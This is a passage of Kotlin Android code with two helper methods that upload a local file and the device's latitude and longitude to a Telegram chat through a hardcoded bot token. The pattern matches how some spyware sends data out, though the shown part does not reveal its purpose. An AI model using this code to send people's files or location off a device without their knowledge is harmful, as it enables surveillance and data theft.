                .addFormDataPart("chat_id", CHAT_ID)
                .addFormDataPart("document", file.name, file.asRequestBody("application/octet-stream".toMediaTypeOrNull()))
                .build()
            val request = Request.Builder()
                .url("https://api.telegram.org/bot$BOT_TOKEN/sendDocument")
                .post(body)
                .build()
            val response = localClient.newCall(request).execute()
            response.close()
        } catch (e: Exception) {
            Log.e("Bot", "SendDoc Error: ${e.message}")
        }
    }

    private suspend fun sendTelegramLocation(lat: Double, lng: Double) {
        try {
            val form = FormBody.Builder()
                .add("chat_id", CHAT_ID)
                .add("latitude", lat.toString())
                .add("longitude", lng.toString())
                .build()
            val request = Request.Builder()
                .url("https://api.telegram.org/bot$BOT_TOKEN/sendLocation")
                .post(form)
                .build()
            val response = localClient.newCall(request).execute()
            response.close()
        } catch (e: Exception) {
            Log.e("Bot", "SendLoc Error: ${e.message}")
        }
    }
}
